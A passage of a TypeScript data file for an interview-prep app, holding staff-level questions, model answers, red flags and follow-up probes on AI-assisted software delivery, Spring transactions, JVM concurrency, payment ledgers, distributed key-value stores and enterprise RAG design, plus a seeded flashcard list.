      "I treat this as a Theory of Constraints problem across the SDLC value stream: (1) **Baseline & Expose the True Metrics**: publish a team dashboard tracking Lead Time, Change Failure Rate, 14-day Code Churn/Rework Rate, and p90 PR Size—explicitly retiring 'AI lines generated'; (2) **Decongest Senior Reviewers**: enforce automated pre-review gates (typecheck, unit/slice tests, ArchUnit/ESLint, automated security/diff-hygiene bot) plus soft PR size ceilings (~350 LOC via stacked PRs) so humans review architecture and invariants, never formatting or broken contracts; (3) **Fix Upstream Entropy**: introduce lightweight Spec-Anchored PR templates (Invariants + Non-Goals + Verification Evidence) and dedicate 15% sprint capacity to test-suite speed (<8 min CI) and platform paved roads.",
    redFlags: [
      "Suggesting 'hire more QA testers' or 'tell senior engineers to review PRs faster' instead of fixing batch size and automated verification.",
      "Defending lines-of-code generated as evidence that the rollout is succeeding.",
    ],
    followUpProbes: [
      "How do you prevent engineers from gaming DORA metrics (e.g., artificially splitting trivial commits to boost Deployment Frequency)?",
      "How do you calculate 'Rework Rate' from Git history cleanly?",
    ],
    tradeOffs: [
      "Tighter CI gates and PR size caps initially feel slower to engineers used to dumping 2,000-line AI PRs, until review wait times drop from 3 days to 2 hours.",
    ],
    sourceLabel: "DORA Report & Thoughtworks AI-First Software Delivery",
    sourceUrl: "https://dora.dev/",
  },
  {
    id: "aisdlc-adv-spec-driven-dev",
    track: "agentic-ai",
    level: "advanced",
    subtopic: "Spec-Driven Development (SDD)",
    title: "Architecting Spec-Driven Development & Contract-First Parallel Agent Workflows",
    prompt:
      "Your full-stack org (Java Spring Boot backend + Next.js TypeScript frontend) wants to run multiple coding agents in parallel on medium-to-large features, but agents keep introducing API schema mismatches, hand-copied DTO drift, and subtle edge-case bugs. Design a Spec-Driven Development (SDD) workflow that prevents drift without turning into heavy waterfall bureaucracy.",
    interviewerIntent:
      "Tests Martin Fowler's SDD levels (Spec-First / Spec-Anchored / Spec-as-Source), OpenAPI contract locks, adaptive sizing, and parallel agent orchestration.",
    expectedConcepts: [
      "Spec-First vs Spec-Anchored vs Spec-as-Source (choosing Spec-Anchored for enterprise apps)",
      "Adaptive S/M/L sizing: trivial fixes skip heavy specs; M/L features require approved spec + contract delta",
      "Wave 0 OpenAPI 3.1 Contract Lock + deterministic TS/Java codegen before parallel Wave 1 builds",
      "Executable Given/When/Then acceptance criteria + explicit Non-Goals preventing scope creep",
      "Merging delta specs back into version-controlled repo memory after verification",
    ],
    recommendedLanguage: "spec",
    starterTemplate: `1. SDD Maturity Choice & Adaptive S/M/L Sizing:\n\n2. Wave 0: Contract Lock (OpenAPI 3.1 + Generated Types):\n\n3. Wave 1: Parallel Backend (Spring) & Frontend (Next.js) Execution:\n\n4. Wave 2: Automated Drift Checks & Spec Archival:`,
    estimatedMinutes: 30,
    isRfcDefense: true,
    seniorAnswer:
      "I would adopt Spec-Anchored Development with adaptive sizing: small bugfixes stay fast, while medium/large features start with a concise 1-page Markdown spec and an OpenAPI 3.1 contract delta reviewed by a human. Once locked, we generate TypeScript types and API clients from OpenAPI, allowing backend Spring Boot and frontend Next.js agents to work in parallel in isolated git worktrees, then verify contract parity in CI.",
    staffUpgrade:
      "I structure this as a 3-Wave Deterministic Software Factory: **Wave 0 (Human-Approved Spec & Contract Lock)**: author a concise spec in `.factory/changes/<id>/` capturing invariants, RFC 9457 error shapes, Non-Goals, and an OpenAPI 3.1 delta, then run deterministic codegen (`openapi-typescript` / Spring DTO sync) so neither agent ever hand-copies an interface; **Wave 1 (Isolated Parallel Worktrees + Slice TDD)**: Spring agent builds `@WebMvcTest`/JUnit slices and Next.js agent builds typed hooks/Vitest tests concurrently against the locked contract; **Wave 2 (Zero-Token Drift Gate + Two-Stage Review)**: CI verifies zero OpenAPI-to-code drift (`tsc --noEmit`, Springdoc contract diff, full test suite), runs focused spec-compliance & security review, and archives the delta spec into canonical `.factory/specs/` so repo truth never rots.",
    redFlags: [
      "Requiring 20-page formal specs for a 5-line CSS or copy fix (kills velocity).",
      "Letting backend and frontend agents invent DTO field names independently and hoping integration works later.",
    ],
    followUpProbes: [
      "When is 'Spec-as-Source' actually appropriate vs. dangerous?",
      "What happens when a backend agent discovers mid-implementation that the locked OpenAPI contract needs a new field?",
    ],
    tradeOffs: [
      "Spec-Anchored SDD adds 15–30 minutes of upfront design review before coding, saving hours of cross-stack debugging and multi-round PR rework.",
    ],
    sourceLabel: "Martin Fowler — Understanding Spec-Driven Development",
    sourceUrl: "https://martinfowler.com/topics/generative-ai.html",
  },
  {
    id: "aisdlc-adv-harness-tdd",
    track: "agentic-ai",
    level: "advanced",
    subtopic: "Context & Harness Engineering",
    title: "Harness Engineering, Agentic TDD & Turning Recurring AI Bugs into Structural Guards",
    prompt:
      "Engineers complain that coding agents 'forget team conventions' across sessions—leaking JPA entities in REST APIs, skipping tenant isolation filters, and writing brittle mocked tests that pass even when code is broken. Design a Harness Engineering and Continuous Prevention system for a Java/TypeScript monorepo.",
    interviewerIntent:
      "Tests modern Staff+ mastery of Context Engineering, deterministic Red-Green-Refactor TDD with agents, ArchUnit/ESLint structural guards, and Fresh Verification gates.",
    expectedConcepts: [
      "Concise, layered Context Engineering (root rules <200 lines + domain specs/lessons loaded on demand)",
      "Strict Agentic Slice TDD (RED failing test verified first -> GREEN minimal code -> REFACTOR)",
      "Escalating recurring defects into deterministic guards (ArchUnit, ESLint, strict TS, Semgrep)",
      "Fresh Verification Gate: requiring actual exit-code-0 test/build evidence on final diff",
      "Scheduled architectural hygiene / 'code garbage collection' to fight codebase bloat",
    ],
    recommendedLanguage: "java",
    estimatedMinutes: 25,
    seniorAnswer:
      "Instead of writing giant system prompts that agents ignore, I'd keep root `AGENTS.md` instructions short and enforceable, require agents to follow Red-Green-Refactor TDD (verifying the test fails before writing production code), and encode team conventions as deterministic automated checks: Java ArchUnit tests banning `@Entity` in controllers, ESLint restricted imports, and tenant-isolation integration tests in CI.",
    staffUpgrade:
      "I treat every recurring agent mistake as a **Harness Bug, not a Prompt Bug**. My architecture has four layers: (1) **Curated Repo Memory**: concise root invariants (`<150` lines) pointing to modular `.factory/specs/` and `.factory/lessons.md` so context stays sharp; (2) **Deterministic Structural Guards**: ArchUnit fitness functions in Spring Boot (enforcing DTO boundaries, constructor injection, tenant-scoped repositories) + strict ESLint/TypeScript + OpenAPI drift checks that fail in <15s locally and in CI; (3) **Pragmatic Slice TDD**: agents must prove a real failing `@WebMvcTest`/Testcontainers or Vitest test (`RED`) before writing implementation (`GREEN`)—banning mock-everything tautologies; (4) **Fresh Verification & Correction Loop**: every post-mortem or recurring PR comment ends with a mandatory `/correct` step adding a lint rule, ArchUnit rule, or regression test so the mistake is permanently extinct.",
    redFlags: [
      "Pasting a 4,000-line engineering handbook into a single prompt file.",
      "Trusting an agent's text claim ('I verified all tests pass') without deterministic CI / fresh command execution.",
    ],
    followUpProbes: [
      "How do you prevent agents from writing tests that merely mock out the exact bug they introduced?",
      "How do you keep ArchUnit and CI checks fast enough that agents don't burn 10 minutes waiting per iteration?",
    ],
    tradeOffs: [
      "Strict structural guards occasionally block quick prototypes; provide an explicit sandbox/prototype branch escape hatch while keeping `main` strictly guarded.",
    ],
    sourceLabel: "Martin Fowler — Harness Engineering & ArchUnit",
    sourceUrl: "https://martinfowler.com/topics/generative-ai.html",
  },
  {
    id: "aisdlc-adv-rfc-org-rollout",
    track: "agentic-ai",
    level: "advanced",
    subtopic: "Principal Leadership & Governance",
    title: "Principal Strategy: 90-Day Regulated Enterprise AI-SDLC Rollout & Governance",
    prompt:
      "You are the Principal Engineer at a SOC2/PCI-regulated FinTech (200 engineers). Security wants to ban all AI coding agents due to IP/secret leakage fears; the CTO wants 100% adoption by next quarter to accelerate delivery. Design a 90-day rollout, governance model, and alignment strategy that satisfies both Security and the CTO.",
    interviewerIntent:
      "Principal-level executive alignment, enterprise AI governance (ZDR, risk tiers, auditability), platform paved roads, and change management.",
    expectedConcepts: [
      "Why blanket bans create Shadow AI and blind mandates create instability",
      "Enterprise Zero-Data-Retention (ZDR) LLM gateway with SSO, spend caps, and secret redaction",
      "Risk-tiered workflow policy (Green/Yellow/Red code zones with escalated human sign-off)",
      "Phased rollout: Phase 1 Security Foundation -> Phase 2 Lighthouse Pilots + DORA Baselines -> Phase 3 Paved Roads",
      "Platform Engineering ownership of vetted internal MCP servers, golden repos, and audit telemetry",
    ],
    recommendedLanguage: "spec",
    starterTemplate: `# Principal 90-Day AI-SDLC Rollout Strategy\n## 1. Aligning Security & CTO (Shared Risk + Velocity Goals):\n## 2. Governance Controls (ZDR, Risk Tiers, Secret Scanning, Audit):\n## 3. Phased Rollout (Weeks 1-4 / 5-8 / 9-12):\n## 4. Measurable Success & Kill-Switch Criteria:`,
    estimatedMinutes: 30,
    isRfcDefense: true,
    seniorAnswer:
      "I'd propose a phased rollout rather than an outright ban or immediate 100% mandate. First, procure an enterprise AI gateway with Zero-Data-Retention (ZDR) contracts, SSO, and pre-commit secret scanning so Security has full audit visibility. Second, classify code into risk tiers (requiring Staff review on auth/payment/PCI code). Third, pilot with 2–3 volunteer teams while tracking DORA metrics before expanding org-wide with golden templates.",
    staffUpgrade:
      "I align Security and the CTO around a shared truth: **a blanket ban guarantees Shadow AI** (engineers pasting proprietary code into personal accounts with zero visibility), while **uncontrolled adoption risks PCI/SOC2 violations and CFR spikes**. My 90-day RFC establishes: (1) **Weeks 1–4 (Secure Paved Road)**: deploy centralized enterprise ZDR LLM gateway + SSO + automated PII/secret redaction + SBOM/license scanning + immutable audit logging, and define 3 explicit risk tiers (Green: tests/docs/scaffolding; Yellow: standard services with mandatory CI + peer review; Red: PCI ledger/auth/crypto requiring Staff+ review & threat check); (2) **Weeks 5–8 (Lighthouse Pilots)**: baseline DORA + rework rate across 3 representative teams, build repo harnesses (ArchUnit, OpenAPI contract checks), and publish honest wins AND failure postmortems; (3) **Weeks 9–12 (Org Scale)**: Platform team ships vetted internal MCP servers & golden starter kits, backed by a peer Champions guild and clear rollback/kill-switch thresholds if CFR rises >10%.",
    redFlags: [
      "Siding exclusively with the CTO (ignoring PCI/SOC2/ZDR) or exclusively with Security (accepting a blanket ban).",
      "Failing to define concrete metrics or rollback/pause criteria for the rollout.",
    ],
    followUpProbes: [
      "A senior Staff engineer on the Payments team publicly refuses to use AI tools, arguing they lower code craftsmanship. How do you handle it?",
      "How do you handle open-source license contamination risks from AI-generated code?",
    ],
    tradeOffs: [
      "Centralizing traffic through an enterprise ZDR gateway adds a small platform team investment upfront, but unlocks rapid compliant adoption of new frontier models without renegotiating security per team.",
    ],
    sourceLabel: "Thoughtworks Tech Radar & StaffEng.com",
    sourceUrl: "https://www.thoughtworks.com/radar",
  },
];

// Enrich key existing Java/Spring & System Design questions with Senior vs Staff/Principal Q&A depth
export const QA_ENRICHMENTS: Record<
  string,
  Pick<
    InterviewQuestion,
    | "seniorAnswer"
    | "staffUpgrade"
    | "redFlags"
    | "followUpProbes"
    | "tradeOffs"
    | "sourceLabel"
    | "sourceUrl"
  >
> = {
  "js-int-transactional": {
    seniorAnswer:
      "Spring `@Transactional` relies on AOP dynamic proxies (CGLIB/JDK). Calling `this.chargeSingle()` from `processBatch()` inside the same bean bypasses the proxy completely, so `REQUIRES_NEW` never executes. Also, Spring only rolls back on unchecked `RuntimeException` and `Error` by default—not checked `PaymentException`. Fix by extracting `chargeSingle` into a separate collaborator bean (e.g., `SingleInvoiceCharger`) and adding `rollbackFor = PaymentException.class`.",
    staffUpgrade:
      "Beyond fixing proxy self-invocation and `rollbackFor`, a Staff engineer immediately warns about **HikariCP connection pool deadlock with `REQUIRES_NEW`**: if `processBatch` ALSO holds an outer transaction, every call to `REQUIRES_NEW` checks out a *second* simultaneous JDBC connection while holding the first. Under concurrent load (`threads >= poolSize`), all threads hold 1 connection waiting for a 2nd -> total production deadlock! Prefer keeping `processBatch` non-transactional or using programmatic `TransactionTemplate` with explicit bounded concurrency.",
    redFlags: [
      "Suggesting `@EnableAspectJAutoProxy(exposeProxy = true)` + `AopContext.currentProxy()` as the first choice instead of clean collaborator extraction.",
      "Missing the HikariCP 2-connection deadlock hazard of nested `REQUIRES_NEW` transactions.",
    ],
    followUpProbes: [
      "What happens if `processBatch` is `@Transactional` and calls a `REQUIRES_NEW` collaborator when 20 threads hit a 20-connection HikariCP pool?",
      "Why does `@Transactional` on a `private` method silently do nothing in CGLIB proxies?",
    ],
    tradeOffs: [
      "Programmatic `TransactionTemplate` is slightly more verbose than `@Transactional`, but gives razor-sharp control over exact transaction boundaries and zero proxy surprises.",
    ],
    sourceLabel: "Baeldung & Spring Framework Transaction Docs",
    sourceUrl: "https://www.baeldung.com/spring-transactional-propagation-isolation",
  },
  "js-adv-jmm-gc": {
    seniorAnswer:
      "Virtual Threads (Java 21) unmount from OS carrier threads on blocking I/O, EXCEPT when blocked inside a `synchronized` block or JNI call—which pins the carrier thread and starves the ForkJoinPool. Fix by replacing `synchronized` around HTTP/DB calls with `ReentrantLock` and detecting pins via `-Djdk.tracePinnedThreads=full` or JFR `jdk.VirtualThreadPinned`. For GC, G1GC targets configurable pause times (~50–200ms) with higher throughput, while Generational ZGC keeps pauses sub-millisecond (<1ms) at slightly lower raw throughput and ~10–15% higher heap overhead.",
    staffUpgrade:
      "I connect all three runtime layers to p99 tail latency: (1) Pinning: note that Java 24 (JEP 491) eliminates `synchronized` pinning, whereas on Java 21 we replace coarse `synchronized` monitors with `ReentrantLock` AND limit concurrency to downstream pools (HikariCP/HTTP) via `Semaphore` so 100k virtual threads don't DDoS Postgres; (2) JMM visibility: explain the exact `happens-before` edges (`volatile` write->read, unlock->lock, thread start/join, `final` field freeze) preventing CPU store-buffer reordering; (3) GC selection: choose Generational ZGC when SLA requires strict <10ms p99 on large heaps (16GB–512GB) and validate allocation rate vs GC threads using JFR continuous profiling in production.",
    redFlags: [
      "Assuming Virtual Threads make CPU-bound tasks faster (they only scale blocking I/O).",
      "Spawning unbounded Virtual Threads without a Semaphore/Bulkhead protecting DB or downstream connection pools.",
    ],
    followUpProbes: [
      "Why can switching blindly to Virtual Threads with `ThreadLocal` object pools (like heavy byte buffers) cause an `OutOfMemoryError`?",
      "What is the difference between `ScopedValue` and `ThreadLocal` in Project Loom?",
    ],
    tradeOffs: [
      "Generational ZGC slashes p999 pause spikes to <1ms, trading ~5–10% peak throughput and extra memory headroom compared to G1GC.",
    ],
    sourceLabel: "Inside Java / OpenJDK Project Loom & ZGC",
    sourceUrl: "https://inside.java/",
  },
  "js-adv-distributed-spring": {
    seniorAnswer:
      "Writing to PostgreSQL and publishing to Kafka are two separate systems—a dual-write problem. Solve it with the **Transactional Outbox Pattern**: insert the order AND an `outbox_events` row in the same local PostgreSQL ACID transaction, then use Debezium CDC (reading Postgres WAL) to reliably stream outbox rows to Kafka. On the consumer side, store processed `event_id`s in a unique-indexed `processed_events` table inside the consumer transaction for idempotency, route poison pills to a Dead-Letter Topic, and wrap external calls in Resilience4j.",
    staffUpgrade:
      "I harden every boundary for production scale: (1) **Outbox Maintenance**: partition `outbox_events` by day or delete immediately after Debezium WAL capture (Debezium reads the WAL insert even if deleted immediately or truncated by partition!) so the table never bloats; (2) **Ordering & Partition Keys**: key Kafka messages by `orderId` or `aggregateId` so state transitions stay ordered per entity; (3) **Idempotency + Saga Compensation**: combine unique `event_id` deduplication with optimistic state-machine guards (`WHERE status = 'RESERVED'`) and explicit compensating events when Inventory fails; (4) **Observability**: propagate W3C `traceparent` headers inside the outbox payload so distributed traces stay connected seamlessly from HTTP -> Postgres -> Debezium -> Kafka -> Inventory Service.",
    redFlags: [
      "Proposing 2-Phase Commit (XA distributed transactions) between PostgreSQL and Kafka.",
      "Assuming Kafka `enable.idempotence=true` alone makes end-to-end DB + consumer processing exactly-once.",
    ],
    followUpProbes: [
      "Why does Debezium CDC scale far better than a `@Scheduled` polling relay running `SELECT * FROM outbox` every 500ms?",
      "How do you replay messages from a Dead-Letter Topic safely without overwriting newer state?",
    ],
    tradeOffs: [
      "Debezium CDC eliminates DB polling load and achieves sub-second lag, but adds Kafka Connect operational complexity vs. a simple `FOR UPDATE SKIP LOCKED` polling relay at low throughput.",
    ],
    sourceLabel: "Microservices.io — Transactional Outbox Pattern",
    sourceUrl: "https://microservices.io/patterns/data/transactional-outbox.html",
  },
  "sd-adv-payment-ledger": {
    seniorAnswer:
      "Model all money movement as an append-only **double-entry ledger** (`ledger_entries` with debits = credits invariant per `transaction_id`, never mutating balances directly without a ledger entry). Require client-generated `Idempotency-Key` headers stored with request payload hash and state machine (`STARTED`, `COMPLETED`, `FAILED`) in the same ACID DB transaction. Lock affected accounts in deterministic sorted order to prevent deadlocks, process PSP webhooks idempotently, and run nightly reconciliation against PSP settlement files.",
    staffUpgrade:
      "At 20,000 TPS, the killer bottleneck is **hot merchant accounts** (e.g., Uber or Amazon receiving 5,000 credits/sec on a single account row, serializing `FOR UPDATE` locks). Solve this with **Sub-Ledger Account Sharding**: split hot merchant accounts into `N` virtual sub-accounts (e.g., 64 shards hashed by `tx_id % 64`) for lock-free parallel credits, and periodically sweep/aggregate into the master balance—plus separate synchronous authorization holds from asynchronous ledger posting where regulatory windows allow. Pair with continuous streaming reconciliation (Kafka -> Flink) alerting on penny discrepancies in minutes rather than next-day batch jobs.",
    redFlags: [
      "Using floating-point `DOUBLE`/`FLOAT` for currency instead of integer minor units (`amount_cents` + `currency`).",
      "Updating `balance = balance - amt` without an immutable double-entry audit trail.",
      "Ignoring hot-merchant row lock contention at 20,000 TPS.",
    ],
    followUpProbes: [
      "What happens if a client retries the exact same `Idempotency-Key` with a DIFFERENT dollar amount?",
      "If the PSP charges the card but our server crashes before receiving the HTTP response, how does your system self-heal?",
    ],
    tradeOffs: [
      "Sub-ledger sharding boosts hot-account write throughput 50x, making real-time exact balance reads require summing `N` shards (or reading a slightly delayed materialized balance).",
    ],
    sourceLabel: "ByteByteGo & Martin Kleppmann (DDIA)",
    sourceUrl: "https://bytebytego.com/",
  },
  "sd-adv-kv-store": {
    seniorAnswer:
      "Partition keys across nodes using **Consistent Hashing with Virtual Nodes** so adding/removing nodes moves only `1/N` of keys and avoids hot skew. Replicate each key to `N` successor nodes (across distinct racks/AZs) with tunable quorums (`W + R > N` for overlap). Handle conflicts via Vector Clocks or LWW, detect failures via Gossip protocol, maintain availability during transient outages via Sloppy Quorum + Hinted Handoff, repair divergence with Merkle Trees, and store data per node using an LSM-tree (WAL -> MemTable -> immutable SSTables + Bloom Filters).",
    staffUpgrade:
      "Principal depth drills into the subtle edge cases of Dynamo/Cassandra: (1) **Why `W + R > N` is NOT strict linearizability**: during sloppy quorum / partial write failures or clock skew, readers can observe non-monotonic reads unless read-repair / Paxos LWT is used; (2) **Tombstones & Compaction**: deletes in LSM-trees write Tombstone markers—heavy delete workloads cause range-scan latency cliffs unless compaction strategy (Leveled vs Size-Tiered) matches read/write ratio; (3) **Tail-Latency Amplification**: use hedged/speculative reads at p95 and rack-aware replica placement so a single slow disk doesn't poison quorum latency.",
    redFlags: [
      "Claiming `W + R > N` guarantees linearizability under network partitions or sloppy quorums.",
      "Forgetting virtual nodes in consistent hashing (leads to severe data/load imbalance).",
    ],
    followUpProbes: [
      "Compare Size-Tiered Compaction (STCS) vs. Leveled Compaction (LCS) in LSM-trees for read-heavy vs. write-heavy workloads.",
      "How do Merkle Trees minimize network bandwidth during anti-entropy repair?",
    ],
    tradeOffs: [
      "LSM-trees deliver blazing sequential write throughput at the cost of write/space amplification during background compaction and slower point lookups without Bloom filters.",
    ],
    sourceLabel: "Amazon Dynamo Paper & Database Internals (Alex Petrov)",
    sourceUrl: "https://www.allthingsdistributed.com/files/amazon-dynamo-sosp2007.pdf",
  },
  "sd-adv-rag-platform": {
    seniorAnswer:
      "Build an incremental ingestion pipeline (CDC/webhooks -> structure-aware chunking -> embedding -> hybrid index storing BM25 + HNSW vectors + document ACL metadata). On query, check a semantic cache first, then run Hybrid Retrieval (BM25 + Vector) with **strict ACL pre-filtering**, fuse results with Reciprocal Rank Fusion (RRF), apply a cross-encoder reranker on top-25 -> top-5 chunks, and stream grounded citations via SSE from a vLLM/continuous-batching serving fleet with PII guardrails.",
    staffUpgrade:
      "Address the three hardest enterprise realities: (1) **ACL Propagation Latency**: when an employee leaves or a doc becomes private, vector metadata updates can lag—store a fast security-group/ACL bitmap or query an authoritative AuthZ sidecar (SpiceDB/Zanzibar) as a pre-filter/post-check gate with <15ms latency so revoked docs NEVER leak; (2) **Multi-Tenant Noisy Neighbor & Cost**: isolate large tenant indexes via partition keys/namespaces, enforce per-tenant TPM/RPM token-bucket rate limits, enable prompt prefix caching, and isolate semantic caches strictly per `(tenant_id, acl_group_hash)` so Tenant A never gets a cached answer meant for Tenant B!; (3) **Continuous Quality**: log retrieval `Recall@k` and groundedness/citation faithfulness on sampled production traffic.",
    redFlags: [
      "Sharing a global semantic cache across tenants or users with different document permissions (catastrophic data leak!).",
      "Post-filtering ACLs after taking top-5 vector results (returns 0 results for users with narrow permissions).",
    ],
    followUpProbes: [
      "How do you handle a massive enterprise document that changes permissions for 10,000 users without re-embedding 50M vectors?",
      "How do PagedAttention and continuous batching in vLLM dramatically improve GPU throughput and TTFT?",
    ],
    tradeOffs: [
      "Cross-encoder reranking boosts precision significantly (+10–20% NDCG) at the cost of ~80–150ms added latency before TTFT.",
    ],
    sourceLabel: "Martin Fowler GenAI Patterns & Hello Interview",
    sourceUrl: "https://martinfowler.com/topics/generative-ai.html",
  },
};

// Pre-seeded Day-1 Leitner SRS Deck: 12 high-yield Staff+ Q&As (3 per flagship pillar)
export const DEFAULT_SEEDED_SRS_IDS: string[] = [
  // Java & Spring Boot (3)
  "js-int-transactional",
  "js-adv-jmm-gc",
  "js-adv-hikari-jpa-locking",
  // System Design (3)
  "sd-adv-payment-ledger",
  "sd-adv-kv-store",
  "sd-adv-staff-migration-multiregion",
  // AI Agents (3)
  "agent-int-workflow-vs-agent",
  "agent-adv-state-mcp-architecture",
  "agent-adv-security-sandboxing",
  // AI-SDLC (3)
  "aisdlc-int-dora-metrics",
  "aisdlc-adv-spec-driven-dev",
  "aisdlc-adv-harness-tdd",
];
